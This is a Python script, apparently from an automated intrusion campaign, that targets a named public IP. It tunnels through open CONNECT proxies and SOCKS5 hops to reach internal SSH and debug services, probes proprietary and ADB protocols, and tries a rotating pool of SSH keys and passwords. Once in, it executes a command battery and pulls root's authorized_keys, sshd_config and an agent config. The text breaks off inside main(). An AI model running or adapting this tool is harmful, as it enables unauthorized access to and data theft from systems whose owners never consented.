#!/usr/bin/env python3
"""Intent 9929 (resume 10063): 2-stage tunnel gate chain probe.

Axis: an opened port itself (22613, 34567, 64098, 64097, 5005, 25526, 63891,
31017, 8888) is treated as a tunnel GATE, not merely an SSH banner endpoint.

Chain (per opened port):
  1) classifikation of the opened port:
       - passive bytes contain "SSH-"        -> direct SSH endpoint
       - presend one write:
           "CONNECT 127.0.0.1:22 HTTP/1.1 + Host + Proxy-Connection + \\r\\n\\r\\n"
           + client SSH banner "SSH-2.0-..."   -> HTTP head
         * " 200" in first line                -> gate (CONNECT proxy)
         * HTTP head but non-200               -> record raw head/body
                                                  (e.g. 25526 503 dial error text)
         * no HTTP response                    -> 64097 opcode probes
                                                  b"\\x00"+{"SessionID":0,"MachineID":...}
                                                  and b"\\x01"; 5005 AWPQ/CNXN probes
  2) gate + banner: same socket continues banner -> KEX -> host_key_sha256
  3) gate without banner: window validity is re-checked on fresh gate
     connections via inner 3456 /version (20B "1.4.1-...") and inner 20001
     pprof cmdline response.
  4) on SSH banner: ssh_probe.BufferedSocket(sock, banner) (suppress_banner
     left False - b3c4b33 variant A baseline) -> paramiko.Transport ->
     FIXED_KEX/KEYS/CIPHERS/DIGESTS -> host_key_sha256 ->
     ssh_probe_9424.build_auth_pairs()/next_auth() BatchMode-style auth ->
     battery_cmd(unique nonce) exec -> read-only 3 paths
     (agent.json, sshd_config, authorized_keys - same commands as
      ssh_suite_9906.read_files).

Two connectivity modes:
  * hop-free direct polling of the gate ports on 124.64.9.117 (default;
    SYN-DROP means opens are brief - short connect timeouts, overlapping
    attempts like watch10000).
  * optional via-hop: SOCKS5 hop -> 124.64.9.117:8888 -> CONNECT
    127.0.0.1:<gate_port> (env HOP_GATE=1).

Read-only only: TCP connect + HTTP CONNECT/GET + SSH handshake/auth/exec cats.
All results are hop-path results and may be hop-layer synthesized.
"""
import hashlib
import json
import os
import socket
import struct
import sys
import threading
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import ssh_probe as sp  # noqa: E402  (patches paramiko for legacy ssh-rsa/group14-sha1)
import ssh_probe_9424 as m9424  # noqa: E402  (build_auth_pairs/next_auth/exec_stream/battery)
import paramiko  # noqa: E402

TARGET_IP = os.environ.get("TARGET_IP", "124.64.9.117")
# ports whose hop-free opening episode was observed (fact 9925) + gateway-like ports
GATE_PORTS = [int(x) for x in os.environ.get(
    "GATE_PORTS",
    "22613,34567,64098,64097,5005,25526,63891,31017,8888").split(",") if x.strip()]
SSH_PORTS = [int(x) for x in os.environ.get(
    "SSH_PORTS", "22,2222,10022").split(",") if x.strip()]
PORT_POLL = GATE_PORTS + SSH_PORTS
HOP_GATE = os.environ.get("HOP_GATE", "1") not in ("0", "", "false")

DEADLINE_S = float(os.environ.get("DEADLINE_S", "1200"))
CONNECT_TIMEOUT = float(os.environ.get("CONNECT_TIMEOUT", "1.0"))
POLL_INTERVAL = float(os.environ.get("POLL_INTERVAL", "0.5"))
HEAD_TIMEOUT = float(os.environ.get("HEAD_TIMEOUT", "6"))
BANNER_TIMEOUT = float(os.environ.get("BANNER_TIMEOUT", "6"))
HANDSHAKE_TIMEOUT = float(os.environ.get("HANDSHAKE_TIMEOUT", "8"))
AUTH_BUDGET = float(os.environ.get("AUTH_BUDGET", "8.0"))
EXEC_TIMEOUT = float(os.environ.get("EXEC_TIMEOUT", "30.0"))
READ_TIMEOUT = float(os.environ.get("READ_TIMEOUT", "15.0"))
# intent 10173 (b): peer closes the exec channel after ~5.2s with no output and
# no exit-status, so the old quick-dead threshold (elapsed < 2.5) never fired
# retries=1.  Widen the threshold (default 9s) and retry once on a fresh channel.
QUICK_DEAD_S = float(os.environ.get("QUICK_DEAD_S", "9.0"))
EXEC_RETRIES = int(os.environ.get("EXEC_RETRIES", "1"))
BATTERY_BUDGET = float(os.environ.get("BATTERY_BUDGET", "90.0"))
PROBE_WAIT = float(os.environ.get("PROBE_WAIT", "0.8"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6"))
MAX_OUTSTANDING = int(os.environ.get("MAX_OUTSTANDING", "3"))
# intent 10173 (a): window-validate only mode (banner -> window_validate -> emit,
# skip ssh_chain) for isolating the window measurement.
WINDOW_ONLY = os.environ.get("WINDOW_ONLY", "0") not in ("0", "", "false")

# smoke-only knob (intent 10112): local paramiko 5.1.0 mock sshd only offers
# rsa-sha2-256/512 host keys, which are absent from ssh_probe.FIXED_KEYS.
# Empty by default -> production uses FIXED_KEYS unchanged.
KEYS_OVERRIDE = tuple(x for x in os.environ.get("KEYS_OVERRIDE", "").split(",")
                      if x.strip())
KEY_TYPES = KEYS_OVERRIDE or sp.FIXED_KEYS

NONCE = "I9929_%d" % int(time.time())
BASE = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
OUT_JSONL = os.environ.get("OUT_JSONL", os.path.join(BASE, "results_9929.jsonl"))
T0 = time.monotonic()
GLOBAL_DEADLINE = T0 + DEADLINE_S

VERSION20 = b"1.4.1-20250311201057"
MACHINE_ID = "boxf3a3ff597ad0d47c96118042cf6da256"
OP64097_0 = b"\x00" + json.dumps({"SessionID": 0, "MachineID": MACHINE_ID}).encode()
OP64097_1 = b"\x01"
ADB_CNXN = struct.pack("<IIIIII", 0x4e584e43, 0x1000001, 0x100000,
                       0, 0, 0x4e584e43 ^ 0xffffffff)
AWPQ_PROBE = b"AWPQ" + b"\x00" * 13

READ_FILES_CMDS = {
    # identical to ssh_suite_9906.read_files (original left untouched)
    "agent_json": "head -c 4096 /ipaas/airship/tools/argus/config/agent.json 2>&1",
    "sshd_config": "head -c 4096 /etc/ssh/sshd_config 2>&1",
    "authorized_keys": "head -c 4096 /root/.ssh/authorized_keys 2>&1",
}

LOCK = threading.Lock()
_EMIT_LOCK = threading.Lock()
STATS = {"opens": {}, "classified": {}, "gate_hit": 0, "ssh_banner": 0,
         "kex_ok": 0, "auth_ok": 0, "nonce_seen": 0, "readonly_ok": 0,
         "via_hop_gate_opens": 0, "errors": {}}
_outstanding = {}
_handling = {}
_stop = threading.Event()


def utc():
    return time.strftime("%H:%M:%S", time.gmtime())


def bump(key, port=None):
    """Increment a counter.

    Bug fix (intent 10094, fact 10090): the per-port counters
    ssh_banner/kex_ok/auth_ok/nonce_seen/readonly_ok are initialised as int
    scalars (STATS above), but bump(key, port) used to assume STATS[key] was a
    dict and died with AttributeError: 'int' object has no attribute 'get' on
    the very first bump("ssh_banner", port) inside ssh_chain -> whole SSH
    chain aborted as gate_ssh_error.  Now: dict counters (opens/classified)
    keep the per-port map; scalar counters are incremented as a total and the
    per-port breakdown is recorded in "<key>_by_port".
    """
    with LOCK:
        if port is not None:
            cur = STATS.get(key, 0)
            if isinstance(cur, dict):
                cur[str(port)] = cur.get(str(port), 0) + 1
            else:
                STATS[key] = (cur or 0) + 1
                per = STATS.get(key + "_by_port")
                if not isinstance(per, dict):
                    per = {}
                    STATS[key + "_by_port"] = per
                per[str(port)] = per.get(str(port), 0) + 1
        else:
            STATS[key] = STATS.get(key, 0) + 1


def bump_class(kind, port):
    with LOCK:
        k = "%s:%s" % (port, kind)
        STATS["classified"][k] = STATS["classified"].get(k, 0) + 1


def emit_row(row):
    compact = dict(row)
    for k in ("exec_stdout", "battery_stdout", "raw_body_head"):
        if compact.get(k):
            compact[k] = compact[k][:600]
    with _EMIT_LOCK:
        print("J9929 " + json.dumps(compact, ensure_ascii=False)[:9000], flush=True)
    try:
        with open(OUT_JSONL, "a") as f:
            f.write(json.dumps(row, ensure_ascii=False) + "\n")
    except Exception:
        pass


def _read_until_head(sock, timeout, cap=65536):
    buf = b""
    end = time.monotonic() + timeout
    while b"\r\n\r\n" not in buf and len(buf) < cap and time.monotonic() < end:
        sock.settimeout(max(0.05, end - time.monotonic()))
        try:
            c = sock.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except OSError:
            break
        if not c:
            break
        buf += c
    return buf


def _read_more(sock, wait, cap=8192):
    data = b""
    end = time.monotonic() + wait
    while time.monotonic() < end and len(data) < cap:
        sock.settimeout(max(0.05, end - time.monotonic()))
        try:
            c = sock.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except OSError:
            break
        if not c:
            break
        data += c
    return data


def _close(sock):
    try:
        if sock is not None:
            sock.close()
    except Exception:
        pass


def ssh_chain(sock, banner_buf, port, row, via="direct", hop=None):
    """banner -> KEX -> host_key_sha256 -> auth -> battery exec -> read_files."""
    transport = None
    try:
        banner_line = ""
        for line in banner_buf.split(b"\n"):
            if line.strip().startswith(b"SSH-"):
                banner_line = line.strip().decode("latin1", "replace")
                break
        row["server_banner"] = banner_line[:120]
        row["banner_len"] = len(banner_buf)
        row["banner_echoed"] = (sp.LOCAL_VERSION.encode() in banner_buf)
        bump("ssh_banner", port)

        # variant A (b3c4b33): BufferedSocket.suppress_banner stays False,
        # paramiko's own default banner is allowed to go out too.
        wrap = sp.BufferedSocket(sock, banner_buf)
        transport = paramiko.Transport(wrap)
        transport.banner_timeout = BANNER_TIMEOUT
        transport.handshake_timeout = HANDSHAKE_TIMEOUT
        transport.auth_timeout = HANDSHAKE_TIMEOUT
        sec = transport.get_security_options()
        sec.kex = sp.FIXED_KEX
        sec.key_types = KEY_TYPES
        sec.ciphers = sp.FIXED_CIPHERS
        sec.digests = sp.FIXED_DIGESTS
        sec.compression = ("none",)
        transport.start_client(timeout=HANDSHAKE_TIMEOUT)
        kend = time.monotonic() + HANDSHAKE_TIMEOUT
        while time.monotonic() < kend:
            if sp.has_remote_key(transport) and transport.local_cipher:
                break
            if not transport.is_active():
                raise RuntimeError("SSH negotiation stopped: %r" %
                                   (transport.get_exception(),))
            time.sleep(0.05)
        else:
            raise TimeoutError("SSH negotiation did not complete")
        key = transport.get_remote_server_key()
        sha = hashlib.sha256(key.asbytes()).hexdigest()
        row["kex_ok"] = True
        row["host_key_type"] = transport.host_key_type
        row["host_key_sha256"] = sha
        row["remote_version"] = transport.remote_version
        row["cipher"] = transport.local_cipher
        with LOCK:
            STATS.setdefault("host_keys", {})[str(port)] = sha
            # intent 10173 (c): attribution needs the (gate_port, hop) pair,
            # since the old i%9 pairing collapsed hop key vs port key.
            if hop:
                STATS.setdefault("host_keys_by_pair", {})[
                    "%s|%s" % (port, hop)] = sha
        row["hop"] = hop
        row["matches_replay_key"] = bool(hop and sha == m9424.KNOWN_REPLAY.get(hop))
        bump("kex_ok", port)

        # auth: rotating pool (control key -> wrong key -> cand keys -> pw)
        aend = time.monotonic() + AUTH_BUDGET
        attempts = 0
        auth_ok = False
        attempted = []
        while time.monotonic() < aend and time.monotonic() < GLOBAL_DEADLINE:
            d = m9424.next_auth()
            if d is None:
                break
            attempts += 1
            rec = {"kind": d.get("kind"), "account": d.get("account"),
                   "key": d.get("key_id")}
            t0 = time.time()
            try:
                if d.get("key_text") is not None:
                    kobj = sp._key_obj(d["key_text"])
                    if kobj is None:
                        rec["error"] = "key_parse_failed"
                        attempted.append(rec)
                        continue
                    transport.auth_publickey(d["account"], kobj)
                else:
                    transport.auth_password(d["account"], d["password"])
                auth_ok = bool(transport.is_authenticated())
                rec["ok"] = auth_ok
            except paramiko.AuthenticationException as exc:
                auth_ok = bool(transport.is_authenticated())
                rec["ok"] = auth_ok
                rec["auth_err"] = str(exc)[:80]
            except Exception as exc:
                rec["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
                rec["dt"] = round(time.time() - t0, 3)
                attempted.append(rec)
                break
            rec["dt"] = round(time.time() - t0, 3)
            attempted.append(rec)
            if auth_ok:
                row["auth_kind"] = d.get("kind")
                row["auth_account"] = d.get("account")
                row["auth_key"] = d.get("key_id")
                break
        row["auth_attempts"] = attempts
        row["auth_tried_tail"] = attempted[-6:]
        row["authenticated"] = auth_ok
        if not auth_ok:
            row["kind"] = "gate_ssh_kex_no_auth"
            row["via"] = via
            emit_row(row)
            return row
        bump("auth_ok", port)

        # unique nonce battery exec on the authenticated transport
        nonce = "%s_P%s_%d" % (NONCE, port, int(time.time() * 1000) % 1000000)
        b_cmd = m9424.battery_cmd(nonce)
        markers = [nonce + m for m in m9424.BATTERY_MARKERS]
        t_budget = min(EXEC_TIMEOUT, BATTERY_BUDGET,
                       max(4.0, GLOBAL_DEADLINE - time.monotonic()))
        bow = exec_with_retry(transport, b_cmd, timeout=t_budget,
                              markers=markers, open_timeout=3.0,
                              retries=EXEC_RETRIES)
        row["battery_nonce"] = nonce
        row["exec_rc"] = bow.get("rc")
        row["exec_len"] = bow.get("chunks_total")
        row["exec_elapsed"] = bow.get("elapsed")
        row["exec_first_byte_t"] = bow.get("first_byte_t")
        row["exec_error"] = bow.get("error")
        row["exec_attempt"] = bow.get("attempt")
        row["exec_quick_dead"] = bow.get("quick_dead")
        row["battery_stdout"] = (bow.get("out") or "")[:6000]
        row["nonce_seen"] = nonce in (bow.get("out") or "")
        if row["nonce_seen"]:
            bump("nonce_seen", port)
        parsed = m9424.parse_battery(nonce, bow.get("out") or "")
        tinfo = {"marker_times": {k.replace(nonce, ""): v
                                  for k, v in (bow.get("marker_times") or {}).items()},
                 "elapsed": bow.get("elapsed"),
                 "first_byte_t": bow.get("first_byte_t"),
                 "chunks": bow.get("chunks")}
        row["marker_times_rel"] = tinfo["marker_times"]
        row["verdict"] = m9424.battery_verdict(parsed, tinfo)
        for k in ("wc_value", "rc_value", "sc_hostname_equal", "sc_boot_id_equal",
                  "sc_uptime_delta", "sc_epoch_delta"):
            row["b_" + k] = parsed.get(k)
        row["sshd_config_section"] = (parsed.get("sshd_config_section") or "")[:600]
        row["agent_json_section"] = (parsed.get("agent_json_section") or "")[:600]

        # read-only 3 paths (same commands as ssh_suite_9906.read_files)
        row["read_only"] = read_files(transport)
        rf = row["read_only"]
        row["readonly_ok"] = bool(
            (rf.get("agent_json") or "").strip() or
            (rf.get("sshd_config") or "").strip() or
            (rf.get("authorized_keys") or "").strip())
        if row["readonly_ok"]:
            bump("readonly_ok", port)
        row["kind"] = "gate_ssh_exec"
        row["via"] = via
        emit_row(row)
        return row
    except Exception as exc:
        row["kind"] = "gate_ssh_error"
        row["via"] = via
        row["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
        with LOCK:
            STATS["errors"][type(exc).__name__] = \
                STATS["errors"].get(type(exc).__name__, 0) + 1
        emit_row(row)
        return row
    finally:
        try:
            if transport is not None:
                transport.close()
        except Exception:
            pass
        _close(sock)


def exec_with_retry(transport, command, timeout, markers=None,
                    open_timeout=3.0, retries=None, max_bytes=65536):
    """intent 10173 (b): exec_stream wrapper with a widened quick-dead window.

    The hop-gate peer accepts the exec channel, emits nothing for ~5.2s and
    then closes it with no exit-status (rc=None).  m9424.exec_stream only
    re-tries when elapsed < 2.5s, so retries=1 never fired.  Here a closed
    channel with 0 bytes and rc None/-1 counts as dead up to QUICK_DEAD_S
    (default 9s) and is retried once on a fresh channel.
    """
    retries = EXEC_RETRIES if retries is None else retries
    if markers is None:
        markers = []
    res = None
    for attempt in range(retries + 1):
        t0 = time.monotonic()
        res = m9424._exec_stream_once(transport, command, timeout, list(markers),
                                      max_bytes, open_timeout)
        res["attempt"] = attempt + 1
        res["attempt_dt"] = round(time.monotonic() - t0, 3)
        dead = (res.get("chunks_total", 0) == 0 and res.get("rc") in (None, -1)
                and not res.get("error")
                and (res.get("elapsed") or 0) <= QUICK_DEAD_S)
        res["quick_dead"] = dead
        if not dead:
            break
        if attempt < retries:
            time.sleep(0.2)
    return res


def read_files(transport):
    """Read-only collection of the 3 files (same commands as ssh_suite_9906)."""
    res = {}
    for k, c in READ_FILES_CMDS.items():
        try:
            bow = exec_with_retry(transport, c, timeout=READ_TIMEOUT, markers=[],
                                  open_timeout=3.0, retries=EXEC_RETRIES)
            res[k] = ((bow.get("out") or "")[:2000]).strip()
        except Exception as e:
            res[k] = "ERR:" + repr(e)[:120]
    return res


def _gate_connect_sock(port, dst_host, dst_port, payload, timeout=HEAD_TIMEOUT):
    """Fresh hop-free connection to port, one write: CONNECT dst + payload."""
    s = socket.create_connection((TARGET_IP, port), timeout=CONNECT_TIMEOUT)
    header = ("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n"
              "Proxy-Connection: keep-alive\r\n\r\n"
              % (dst_host, dst_port, dst_host, dst_port)).encode()
    s.sendall(header + (payload or b""))
    buf = _read_until_head(s, timeout)
    head, sep, rest = buf.partition(b"\r\n\r\n")
    first = (head.split(b"\r\n", 1)[0].decode("latin1", "replace") if head else "")
    return s, first, sep, rest


def _gate_connect_sock_hop(hop, port, dst_host, dst_port, payload,
                           timeout=HEAD_TIMEOUT):
    """Same as _gate_connect_sock but through hop -> 8888 -> CONNECT gate port."""
    s, rest0 = hop_gate_once(hop, port)
    header = ("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n"
              "Proxy-Connection: keep-alive\r\n\r\n"
              % (dst_host, dst_port, dst_host, dst_port)).encode()
    s.sendall(header + (payload or b""))
    buf = rest0 + _read_until_head(s, timeout, cap=65536)
    head, sep, rest = buf.partition(b"\r\n\r\n")
    first = (head.split(b"\r\n", 1)[0].decode("latin1", "replace") if head else "")
    return s, first, sep, rest


def window_validate(port, hop=None):
    """Re-check the gate window on fresh gate connections: inner 3456 /version
    (20B) and inner 20001 pprof cmdline.

    intent 10173 (a): hop is the SOCKS5 hop used for the gate (via=hop8888);
    when hop is None the gate is dialled hop-free (direct).
    """
    out = {"3456": {"ok": False}, "20001": {"ok": False},
           "via": ("hop8888" if hop else "direct")}
    # --- inner 3456 /version (pipelined) ---
    s = None
    try:
        payload = (b"GET /version HTTP/1.1\r\nHost: 127.0.0.1\r\n"
                   b"Connection: close\r\n\r\n")
        if hop:
            s, first, sep, rest = _gate_connect_sock_hop(
                hop, port, "127.0.0.1", 3456, payload)
        else:
            s, first, sep, rest = _gate_connect_sock(port, "127.0.0.1", 3456, payload)
        out["3456"]["first"] = first[:80]
        data = rest + _read_more(s, PROBE_WAIT)
        out["3456"]["len"] = len(data)
        out["3456"]["hit_version20"] = (VERSION20 in data)
        out["3456"]["head"] = data[:200].decode("latin1", "replace")
        if " 200" in first and VERSION20 in data:
            out["3456"]["ok"] = True
    except Exception as exc:
        out["3456"]["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
    finally:
        _close(s)
    # --- inner 20001 pprof cmdline ---
    s = None
    try:
        payload = (b"GET /debug/pprof/cmdline HTTP/1.1\r\nHost: 127.0.0.1\r\n"
                   b"Connection: close\r\n\r\n")
        if hop:
            s, first, sep, rest = _gate_connect_sock_hop(
                hop, port, "127.0.0.1", 20001, payload)
        else:
            s, first, sep, rest = _gate_connect_sock(port, "127.0.0.1", 20001, payload)
        out["20001"]["first"] = first[:80]
        data = rest + _read_more(s, PROBE_WAIT)
        out["20001"]["len"] = len(data)
        out["20001"]["http200"] = (data.startswith(b"HTTP/") and b" 200" in data.split(b"\r\n", 1)[0])
        out["20001"]["head"] = data[:200].decode("latin1", "replace")
        out["20001"]["ok"] = bool(out["20001"]["http200"] or len(data) > 0)
    except Exception as exc:
        out["20001"]["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
    finally:
        _close(s)
    return out


def opcode_probes(port):
    """No-HTTP-response case: 64097 opcode JSON / 0x01, 5005 AWPQ/CNXN."""
    out = {"payloads": []}
    probes = [
        ("op64097_00_json", OP64097_0),
        ("op64097_01", OP64097_1),
        ("adb_cnxn", ADB_CNXN),
        ("awpq", AWPQ_PROBE),
    ]
    for name, payload in probes:
        s = None
        rec = {"name": name, "sent": len(payload)}
        try:
            s = socket.create_connection((TARGET_IP, port), timeout=CONNECT_TIMEOUT)
            s.sendall(payload)
            d = _read_more(s, PROBE_WAIT + 0.4)
            rec["len"] = len(d)
            rec["head"] = d[:200].decode("latin1", "replace")
            rec["hex"] = d[:64].hex()
            rec["cnxn"] = d.startswith(b"CNXN")
            rec["awpq"] = (b"AWPQ" in d)
            rec["peer_info"] = (b"MachineID" in d or b"SessionID" in d)
        except Exception as exc:
            rec["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
        finally:
            _close(s)
        out["payloads"].append(rec)
    return out


_window_cache = {}


def window_validate_cached(port, hop=None):
    """Measure once per (port, hop) pair on fresh gate connections, then reuse
    (cached=True) so every gate hit row still carries a non-null window_valid."""
    key = "%s|%s" % (port, hop or "")
    with LOCK:
        prev = _window_cache.get(key)
    if prev is not None:
        out = dict(prev)
        out["cached"] = True
        return out
    out = window_validate(port, hop=hop)
    with LOCK:
        _window_cache[key] = out
    return out


def handle_open(port, sock, via="direct", initial=b"", via_hop=None):
    """Classify an opened port (gate / HTTP / opcode / SSH) and chain."""
    row = {"intent": 9929, "kind": "open", "port": port, "via": via,
           "ts": utc(), "nonce": NONCE}
    if via_hop:
        row["hop"] = via_hop
    try:
        # ------- passive / direct SSH banner check -------------------------
        passive = initial + _read_more(sock, 0.35)
        if b"SSH-" in passive:
            row["classification"] = "ssh_direct"
            bump_class("ssh_direct", port)
            ssh_chain(sock, passive, port, row, via=via, hop=via_hop)
            return
        # server-first SSH?? For SSH ports: send client banner and wait too.
        if port in SSH_PORTS:
            try:
                sock.sendall((sp.LOCAL_VERSION + "\r\n").encode())
            except Exception:
                pass
            more = _read_more(sock, 0.8)
            if b"SSH-" in more:
                row["classification"] = "ssh_direct"
                bump_class("ssh_direct", port)
                ssh_chain(sock, more, port, row, via=via, hop=via_hop)
                return
            passive += more

        # ------- gate CONNECT presend (ONE write) --------------------------
        header = ("CONNECT 127.0.0.1:22 HTTP/1.1\r\nHost: 127.0.0.1:22\r\n"
                  "Proxy-Connection: keep-alive\r\n\r\n").encode()
        presend = (sp.LOCAL_VERSION + "\r\n").encode()
        sock.sendall(header + presend)
        row["presend_bytes"] = len(header) + len(presend)
        buf = _read_until_head(sock, HEAD_TIMEOUT)
        head, sep, rest = buf.partition(b"\r\n\r\n")
        first = (head.split(b"\r\n", 1)[0].decode("latin1", "replace")
                 if head else "")
        row["head_first"] = first[:120]
        row["head_len"] = len(buf)

        if sep and b" 200" in head.split(b"\r\n", 1)[0]:
            row["classification"] = "gate_connect200"
            bump_class("gate_connect200", port)
            bump("gate_hit")
            # --- try to get the inner SSH banner on the same socket --------
            banner = m9424.read_server_banner(sock, rest, BANNER_TIMEOUT)
            row["banner_len"] = len(banner)
            row["banner_raw"] = banner[:160].decode("latin1", "replace")
            row["banner_hex"] = banner[:64].hex()
            # intent 10173 (a): the window validity must be measured on the
            # SAME gate port even when the inner SSH banner arrives.  Measure
            # it on fresh gate connections BEFORE handing the socket to
            # ssh_chain (which closes the socket on return).
            if b"SSH-" in banner and not WINDOW_ONLY:
                row["window_valid"] = window_validate_cached(port, hop=via_hop)
            if b"SSH-" in banner:
                row["kind"] = "gate_ssh"
                ssh_chain(sock, banner, port, row, via=via, hop=via_hop)
                return
            # --- no banner: validate the window with inner 3456/20001 ------
            if row.get("window_valid") is None:
                row["window_valid"] = window_validate_cached(port, hop=via_hop)
            row["kind"] = "gate_no_banner"
            emit_row(row)
            return

        if head:
            row["classification"] = "http_non200"
            bump_class("http_non200", port)
            body = rest + _read_more(sock, PROBE_WAIT)
            row["raw_head"] = head[:400].decode("latin1", "replace")
            row["raw_body_head"] = body[:400].decode("latin1", "replace")
            row["raw_body_len"] = len(body)
            row["kind"] = "http_non200"
            emit_row(row)
            return

        # ------- no HTTP response: opcode probes (fresh sockets) -----------
        row["classification"] = "no_http_response"
        bump_class("no_http_response", port)
        row["passive_hex"] = passive[:64].hex()
        row["opcode"] = opcode_probes(port)
        row["kind"] = "opcode_probe"
        emit_row(row)
        return
    except Exception as exc:
        row["kind"] = "open_error"
        row["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
        with LOCK:
            STATS["errors"][type(exc).__name__] = \
                STATS["errors"].get(type(exc).__name__, 0) + 1
        emit_row(row)
        return
    finally:
        _close(sock)


def attempt_connect(port):
    with LOCK:
        n = _outstanding.get(port, 0)
        if n >= MAX_OUTSTANDING:
            return
        _outstanding[port] = n + 1
    s = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(CONNECT_TIMEOUT)
        t0 = time.time()
        s.connect((TARGET_IP, port))
        dt = round((time.time() - t0) * 1000.0, 1)
        bump("opens", port)
        with LOCK:
            if _handling.get(port):
                _close(s)
                return
            _handling[port] = True
        try:
            handle_open(port, s, via="direct")
        finally:
            s = None
            with LOCK:
                _handling[port] = False
        time.sleep(0.2)
    except Exception:
        _close(s)
    finally:
        with LOCK:
            _outstanding[port] = max(0, _outstanding.get(port, 1) - 1)


def port_poller(port):
    while time.monotonic() < GLOBAL_DEADLINE and not _stop.is_set():
        th = threading.Thread(target=attempt_connect, args=(port,), daemon=True)
        th.start()
        time.sleep(POLL_INTERVAL)


# ---------------------------------------------------------------------------
# optional: via-hop path  SOCKS5 hop -> 8888 -> CONNECT 127.0.0.1:<gate_port>
# ---------------------------------------------------------------------------
def hop_gate_once(hop, gate_port):
    """Open 8888 through hop, CONNECT 127.0.0.1:gate_port, return socket."""
    s = m9424.socks5_open(hop, OUTER_TIMEOUT)
    try:
        head = ("CONNECT 127.0.0.1:%d HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
                "Proxy-Connection: keep-alive\r\n\r\n" % (gate_port, gate_port)).encode()
        s.sendall(head)
        buf = _read_until_head(s, HEAD_TIMEOUT)
        h, sep, rest = buf.partition(b"\r\n\r\n")
        first = (h.split(b"\r\n", 1)[0].decode("latin1", "replace") if h else "")
        if not sep or b" 200" not in h.split(b"\r\n", 1)[0]:
            _close(s)
            raise OSError("8888 gate connect: " + first[:80])
        return s, rest
    except Exception:
        _close(s)
        raise


def hop_gate_worker():
    """intent 10173 (c): hop and gate_port are rotated INDEPENDENTLY.

    Before: hop = HOPS[i%9], gate_port = GATE_PORTS[i%9] -> each gate port was
    always paired with exactly one hop, so a host_key matching KNOWN_REPLAY[hop]
    could not be attributed to the hop (fixed hop key) vs the gate port (port's
    own key).  Now the outer loop is the gate port and every gate port is
    repeated against ALL 9 hops in series:
        pairs = [(gate_port, hop) for hop in HOPS for gate_port in GATE_PORTS]  # hop-outer
    """
    hops = list(m9424.HOPS)
    # hop-outer round-robin: round r tries every gate port with hops[r] so all
    # 9 gate ports are visited every round (gate-outer would exhaust the 1200s
    # budget on the first ~5 ports and never reach 8888).
    pairs = [(gp, h) for h in hops for gp in GATE_PORTS]
    cursor = [0]
    with LOCK:
        STATS["hop_gate_pairs"] = len(pairs)
    while time.monotonic() < GLOBAL_DEADLINE and not _stop.is_set():
        with LOCK:
            i = cursor[0]
            cursor[0] += 1
        gate_port, hop = pairs[i % len(pairs)]
        s = None
        try:
            s, rest = hop_gate_once(hop, gate_port)
            bump("via_hop_gate_opens")
            bump_class("via_hop_gate_open", gate_port)
            with LOCK:
                per = STATS.setdefault("via_hop_opens_by_pair", {})
                k = "%s|%s" % (gate_port, hop)
                per[k] = per.get(k, 0) + 1
            # 8888 returned 200 for CONNECT 127.0.0.1:gate_port: from here the
            # stream goes to the gate port; classify it the same way
            handle_open(gate_port, s, via="hop8888", initial=rest, via_hop=hop)
            s = None
        except Exception:
            pass
        finally:
            _close(s)
        time.sleep(0.05)


def summarize():
    try:
        recs = [json.loads(l) for l in open(OUT_JSONL) if l.strip()]
    except Exception:
        recs = []
    summary = {
        "intent": 9929, "nonce": NONCE, "target": TARGET_IP,
        "gate_ports": GATE_PORTS, "ssh_ports": SSH_PORTS,
        "stats": STATS, "records": len(recs),
        "elapsed_s": round(time.monotonic() - T0, 1),
        "gate_hits": [{"port": r.get("port"), "via": r.get("via"),
                       "head_first": r.get("head_first"),
                       "banner_len": r.get("banner_len"),
                       "banner_raw": r.get("banner_raw"),
                       "window_valid": r.get("window_valid")}
                      for r in recs if r.get("classification") == "gate_connect200"][:30],
        "hop_gate_pairs": STATS.get("hop_gate_pairs"),
        "host_keys_by_pair": STATS.get("host_keys_by_pair", {}),
        "via_hop_opens_by_pair": STATS.get("via_hop_opens_by_pair", {}),
        "ssh_rows": [{"port": r.get("port"), "via": r.get("via"),
                      "hop": r.get("hop"),
                      "matches_replay_key": r.get("matches_replay_key"),
                      "exec_attempt": r.get("exec_attempt"),
                      "exec_quick_dead": r.get("exec_quick_dead"),
                      "exec_len": r.get("exec_len"),
                      "exec_rc": r.get("exec_rc"),
                      "server_banner": r.get("server_banner"),
                      "host_key_sha256": r.get("host_key_sha256"),
                      "remote_version": r.get("remote_version"),
                      "cipher": r.get("cipher"),
                      "authenticated": r.get("authenticated"),
                      "auth_kind": r.get("auth_kind"),
                      "auth_account": r.get("auth_account"),
                      "auth_key": r.get("auth_key"),
                      "nonce_seen": r.get("nonce_seen"),
                      "verdict": r.get("verdict"),
                      "readonly_ok": r.get("readonly_ok"),
                      "read_only": (r.get("read_only") or {})}
                     for r in recs if r.get("server_banner")][:20],
    }
    print("SUMMARY_9929 " + json.dumps(summary, ensure_ascii=False)[:30000], flush=True)
    try:
        with open(os.path.join(BASE, "summary_9929.json"), "w") as f:
            json.dump(summary, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


def main():
    info = m9424.build_auth_pairs()
    print("START9929 " + json.dumps({
        "nonce": NONCE, "target": TARGET_IP, "gate_ports": GATE_PORTS,
        "ssh_ports": SSH_PORTS, "hop_gate": HOP_GATE, "deadline_s": DEADLINE_S,
        "connect_timeout": CONNECT_TIMEOUT, "poll_interval": POLL_INTERVAL,
        "head_timeout": HEAD_TIMEOUT, "banner_timeout": BANNER_TIMEOUT,
        "handshake_timeout": HANDSHAKE_TIMEOUT, "auth_budget": AUTH_BUDGET,
        "exec_timeout": EXEC_TIMEOUT, "battery_budget": BATTERY_BUDGET,
